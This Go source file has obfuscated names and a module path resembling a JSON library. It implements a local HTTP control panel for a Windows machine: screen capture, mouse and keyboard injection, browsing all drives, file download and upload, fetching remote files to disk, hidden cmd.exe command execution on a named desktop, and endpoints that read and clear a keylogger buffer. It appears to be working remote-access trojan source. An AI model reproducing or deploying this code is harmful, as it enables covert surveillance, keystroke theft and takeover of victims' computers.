package x

import (
	"bytes"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"io"
	"mime"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
	"unsafe"

	ui "github.com/kittymeow0x0/gojason/internal/p/k/g/u"
)

const dhp = 8080

type wb struct {
	d    *ds
	ln   net.Listener
	srv  *http.Server
	h    http.Handler
	port int
}

type fent struct {
	Name string `json:"name"`
	Path string `json:"path"`
	Dir  bool   `json:"dir"`
	Size int64  `json:"size"`
}

func wbn(d *ds) (*wb, int) {
	start := dhp
	if v := os.Getenv(httpPortEnv); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n < 65536 {
			start = n
		}
	}
	for port := start; port < 65536 && port < start+32; port++ {
		ln, err := net.Listen("tcp", "127.0.0.1:"+strconv.Itoa(port))
		if err != nil {
			continue
		}
		a := &wb{d: d, ln: ln, port: port}
		a.h = a.routes()
		a.srv = &http.Server{Handler: a.h, ReadHeaderTimeout: 10 * time.Second}
		go a.srv.Serve(ln)
		return a, port
	}
	return nil, 0
}

func (a *wb) close() {
	if a == nil || a.srv == nil {
		return
	}
	_ = a.srv.Close()
}

func (a *wb) routes() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/", a.index)
	mux.HandleFunc("/frame.jpg", a.frame)
	mux.HandleFunc("/input", a.input)
	mux.HandleFunc("/health", a.health)
	mux.HandleFunc("/ls", a.list)
	mux.HandleFunc("/download", a.download)
	mux.HandleFunc("/zip", a.zipStart)
	mux.HandleFunc("/zip/status", a.zipStatus)
	mux.HandleFunc("/upload", a.upload)
	mux.HandleFunc("/fetch", a.fetch)
	mux.HandleFunc("/exec", a.command)
	mux.HandleFunc("/keys", a.keys)
	mux.HandleFunc("/keys/clear", a.keysClear)
	return mux
}

func hp(port int) bool {
	if port <= 0 {
		return false
	}
	client := &http.Client{Timeout: 2 * time.Second}
	resp, err := client.Get("http://127.0.0.1:" + strconv.Itoa(port) + "/health")
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return false
	}
	b, _ := io.ReadAll(resp.Body)
	return string(b) == "ok"
}

func hw(port int, timeout time.Duration) bool {
	deadline := time.Now().Add(timeout)
	for {
		if hp(port) {
			return true
		}
		if time.Now().After(deadline) {
			return false
		}
		time.Sleep(200 * time.Millisecond)
	}
}

func wj(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(v)
}

func (a *wb) index(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	_, _ = io.WriteString(w, ui.HTML)
}

func (a *wb) health(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/plain")
	_, _ = io.WriteString(w, "ok")
}

func (a *wb) frame(w http.ResponseWriter, r *http.Request) {
	var buf bytes.Buffer
	err := a.d.withFrame(func(fw, fh int, src []byte) error {
		img := image.NewRGBA(image.Rect(0, 0, fw, fh))
		dst := img.Pix
		for i := 0; i < len(src); i += 4 {
			dst[i] = src[i+2]
			dst[i+1] = src[i+1]
			dst[i+2] = src[i]
			dst[i+3] = 255
		}
		return jpeg.Encode(&buf, img, &jpeg.Options{Quality: 70})
	})
	if err != nil {
		http.Error(w, "capture failed", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "image/jpeg")
	w.Header().Set("Cache-Control", "no-store")
	_, _ = w.Write(buf.Bytes())
}

func (a *wb) input(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var ev struct {
		Type  string `json:"type"`
		X     int    `json:"x"`
		Y     int    `json:"y"`
		Mask  uint8  `json:"mask"`
		Key   uint32 `json:"key"`
		Down  bool   `json:"down"`
		Delta int32  `json:"delta"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&ev); err != nil {
		http.Error(w, "bad input", http.StatusBadRequest)
		return
	}
	switch ev.Type {
	case "pointer":
		a.d.pointer(ev.Mask, ev.X, ev.Y)
	case "wheel":
		a.d.wheel(ev.X, ev.Y, ev.Delta)
	case "key":
		a.d.key(ev.Key, ev.Down)
	}
	w.WriteHeader(http.StatusNoContent)
}

func (a *wb) list(w http.ResponseWriter, r *http.Request) {
	path := strings.TrimSpace(r.URL.Query().Get("path"))
	entries := make([]fent, 0, 32)
	if path == "" {
		for c := byte('A'); c <= 'Z'; c++ {
			root := string(c) + `:\`
			if fi, err := os.Stat(root); err == nil && fi.IsDir() {
				entries = append(entries, fent{Name: root, Path: root, Dir: true})
			}
		}
	} else {
		items, err := os.ReadDir(path)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		for _, item := range items {
			info, _ := item.Info()
			e := fent{Name: item.Name(), Path: filepath.Join(path, item.Name()), Dir: item.IsDir()}
			if info != nil {
				e.Size = info.Size()
			}
			entries = append(entries, e)
		}
		sort.Slice(entries, func(i, j int) bool {
			if entries[i].Dir != entries[j].Dir {
				return entries[i].Dir
			}
			return strings.ToLower(entries[i].Name) < strings.ToLower(entries[j].Name)
		})
	}
	wj(w, entries)
}

func (a *wb) download(w http.ResponseWriter, r *http.Request) {
	path := r.URL.Query().Get("path")
	if path == "" {
		http.Error(w, "missing path", http.StatusBadRequest)
		return
	}
	f, err := os.Open(path)
	if err != nil {
		http.Error(w, err.Error(), http.StatusNotFound)
		return
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil || fi.IsDir() {
		http.Error(w, "not a file", http.StatusBadRequest)
		return
	}
	w.Header().Set("Content-Disposition", mime.FormatMediaType("attachment", map[string]string{"filename": fi.Name()}))
	http.ServeContent(w, r, fi.Name(), fi.ModTime(), f)
}

func (a *wb) upload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if err := r.ParseMultipartForm(32 << 20); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	file, hdr, err := r.FormFile("file")
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	defer file.Close()
	dir := strings.TrimSpace(r.URL.Query().Get("path"))
	if dir == "" {
		dir = defaultDownloadDir()
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	name := filepath.Base(hdr.Filename)
	if name == "" || name == "." || name == `\` || name == "/" {
		http.Error(w, "bad filename", http.StatusBadRequest)
		return
	}
	dst := filepath.Join(dir, name)
	out, err := os.Create(dst)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	n, err := io.Copy(out, file)
	cerr := out.Close()
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	if cerr != nil {
		http.Error(w, cerr.Error(), http.StatusInternalServerError)
		return
	}
	wj(w, map[string]any{"ok": true, "path": dst, "size": n})
}

func (a *wb) fetch(w http.ResponseWriter, r *http.Request) {
	src := strings.TrimSpace(r.URL.Query().Get("url"))
	if src == "" {
		http.Error(w, "missing url", http.StatusBadRequest)
		return
	}
	dst := strings.TrimSpace(r.URL.Query().Get("path"))
	if dst == "" {
		dst = filepath.Join(defaultDownloadDir(), urlName(src))
	} else if fi, err := os.Stat(dst); err == nil && fi.IsDir() {
		dst = filepath.Join(dst, urlName(src))
	}
	req, err := http.NewRequestWithContext(r.Context(), http.MethodGet, src, nil)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		http.Error(w, resp.Status, http.StatusBadGateway)
		return
	}
	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	out, err := os.Create(dst)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	n, err := io.Copy(out, resp.Body)
	cerr := out.Close()
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadGateway)
		return
	}
	if cerr != nil {
		http.Error(w, cerr.Error(), http.StatusInternalServerError)
		return
	}
	wj(w, map[string]any{"ok": true, "path": dst, "size": n})
}

func (a *wb) command(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost && r.Method != http.MethodGet {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	_ = r.ParseForm()
	cmd := strings.TrimSpace(r.FormValue("cmd"))
	if cmd == "" {
		http.Error(w, "missing cmd", http.StatusBadRequest)
		return
	}
	out, err := runDesktopCommand(a.d.name, cmd, 60*time.Second)
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	if err != nil {
		_, _ = fmt.Fprintf(w, "%s[error] %v", out, err)
		return
	}
	_, _ = io.WriteString(w, out)
}

func (a *wb) keys(w http.ResponseWriter, r *http.Request) {
	if klog == nil {
		wj(w, map[string]any{"lines": []kln{}, "current": "", "count": 0})
		return
	}
	lines, current := klog.snapshot()
	klog.mu.Lock()
	count := len(klog.entries)
	klog.mu.Unlock()
	wj(w, map[string]any{"lines": lines, "current": current, "count": count})
}

func (a *wb) keysClear(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if klog != nil {
		klog.clear()
	}
	w.WriteHeader(http.StatusNoContent)
}

func defaultDownloadDir() string {
	if home, err := os.UserHomeDir(); err == nil && home != "" {
		dir := filepath.Join(home, "Downloads")
		if err := os.MkdirAll(dir, 0o755); err == nil {
			return dir
		}
		return home
	}
	return os.TempDir()
}

func urlName(raw string) string {
	u, err := url.Parse(raw)
	if err == nil {
		base := filepath.Base(u.Path)
		if base != "" && base != "." && base != "/" && base != `\` {
			return base
		}
	}
	return "download.bin"
}

func runDesktopCommand(desktopName, command string, timeout time.Duration) (string, error) {
	comspec := os.Getenv("ComSpec")
	if comspec == "" {
		comspec = `C:\Windows\System32\cmd.exe`
	}
	line, err := syscall.UTF16FromString(`"` + comspec + `" /c ` + command)
	if err != nil {
		return "", err
	}
	tmp, err := os.CreateTemp("", "cmd-*.tmp")
	if err != nil {
		return "", err
	}
	tmpName := tmp.Name()
	null, err := os.Open(os.DevNull)
	if err != nil {
		tmp.Close()
		_ = os.Remove(tmpName)
		return "", err
	}
	outH := syscall.Handle(tmp.Fd())
	inH := syscall.Handle(null.Fd())
	_ = syscall.SetHandleInformation(outH, syscall.HANDLE_FLAG_INHERIT, syscall.HANDLE_FLAG_INHERIT)
	_ = syscall.SetHandleInformation(inH, syscall.HANDLE_FLAG_INHERIT, syscall.HANDLE_FLAG_INHERIT)
	si := startupInfoW{
		Cb:        uint32(unsafe.Sizeof(startupInfoW{})),
		Desktop:   wide(desktopName),
		Flags:     startupUseStdHandles,
		StdInput:  inH,
		StdOutput: outH,
		StdErr:    outH,
	}
	var pi processInformation
	var dirPtr *uint16
	if home, err := os.UserHomeDir(); err == nil && home != "" {
		if fi, err := os.Stat(home); err == nil && fi.IsDir() {
			dirPtr = wide(home)
		}
	}
	r, _, e := createProcessW.Call(
		0,
		uintptr(unsafe.Pointer(&line[0])),
		0,
		0,
		1,
		uintptr(createNoWindow),
		0,
		uintptr(unsafe.Pointer(dirPtr)),
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	runtime.KeepAlive(line)
	runtime.KeepAlive(si)
	runtime.KeepAlive(pi)
	runtime.KeepAlive(dirPtr)
	if r == 0 {
		null.Close()
		tmp.Close()
		_ = os.Remove(tmpName)
		return "", e
	}
	_ = syscall.CloseHandle(pi.Thread)
	ev, werr := syscall.WaitForSingleObject(pi.Process, uint32(timeout/time.Millisecond))
	timedOut := false
	if ev == waitTimeout {
		timedOut = true
		_, _, _ = terminateProcess.Call(uintptr(pi.Process), 1)
		_, _ = syscall.WaitForSingleObject(pi.Process, 5000)
	}
	var exitCode uint32
	if werr == nil && !timedOut {
		_ = syscall.GetExitCodeProcess(pi.Process, &exitCode)
	}
	_ = syscall.CloseHandle(pi.Process)
	null.Close()
	_, _ = tmp.Seek(0, io.SeekStart)
	outBytes, _ := io.ReadAll(tmp)
	tmp.Close()
	_ = os.Remove(tmpName)
	if timedOut {
		return string(outBytes), fmt.Errorf("timeout after %s", timeout)
	}
	if werr != nil {
		return string(outBytes), werr
	}
	if exitCode != 0 {
		return string(outBytes), fmt.Errorf("exit code %d", exitCode)
	}
	return string(outBytes), nil
}
